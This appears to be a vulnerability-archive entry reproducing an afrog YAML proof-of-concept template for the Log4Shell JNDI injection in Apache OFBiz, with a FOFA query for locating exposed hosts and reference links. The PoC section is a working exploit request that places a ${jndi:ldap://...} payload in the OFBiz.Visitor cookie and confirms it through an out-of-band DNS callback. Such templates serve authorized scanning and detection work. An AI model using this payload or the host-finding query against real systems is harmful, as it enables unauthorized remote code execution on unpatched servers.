---
title: 'apache-ofbiz-log4j-rce: Apache OFBiz Log4j JNDI RCE'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache OFBiz
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-ofbiz-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/SsnNKYygMb0CLwJPig7kva3lxgKnZvGtacBnZh5hS5OaesTjtl4IhmXQx6ey2mmrZWi7yY2IiBj70d7wNtGQ8YWGLNJS
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-ofbiz-log4j-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/apache-ofbiz-log4shell-rce
- https://www.acunetix.com/vulnerabilities/web/apache-ofbiz-log4shell-rce/
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_ofbiz_log4j_rce/
- https://www.youtube.com/watch?v=Xq8SaB_uwKg
- https://github.com/vishal12300/all_nuclei_templatess/blob/main/apache-ofbiz-log4j-rce.yaml
- https://www.rapid7.com/blog/post/2024/09/05/cve-2024-45195-apache-ofbiz-unauthenticated-remote-code-execution-fixed/
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
---

# apache-ofbiz-log4j-rce: Apache OFBiz Log4j JNDI RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SsnNKYygMb0CLwJPig7kva3lxgKnZvGtacBnZh5hS5OaesTjtl4IhmXQx6ey2mmrZWi7yY2IiBj70d7wNtGQ8YWGLNJS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache OFBiz
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Apache_OFBiz"

## PoC

```yaml
id: apache-ofbiz-log4j-rce

info:
  name: Apache OFBiz Log4j JNDI RCE
  author: pdteam
  severity: critical
  verified: true
  description: |-
    fofa: app="Apache_OFBiz"
  tags: apache,ofbiz,log4j,rce,jndi
  created: 2023/07/02

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /webtools/control/main
      headers:
        Cookie: OFBiz.Visitor=${jndi:ldap://{{oobDNS}}}
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_apache-ofbiz-log4j-rce-apache-ofbiz-log4j-jndi-rce.yaml`](../../pocs/2025/2025_apache-ofbiz-log4j-rce-apache-ofbiz-log4j-jndi-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-ofbiz-log4j-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-ofbiz-log4j-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/apache-ofbiz-log4shell-rce
- https://www.acunetix.com/vulnerabilities/web/apache-ofbiz-log4shell-rce/
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_ofbiz_log4j_rce/
- https://www.youtube.com/watch?v=Xq8SaB_uwKg
- https://github.com/vishal12300/all_nuclei_templatess/blob/main/apache-ofbiz-log4j-rce.yaml
- https://www.rapid7.com/blog/post/2024/09/05/cve-2024-45195-apache-ofbiz-unauthenticated-remote-code-execution-fixed/
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
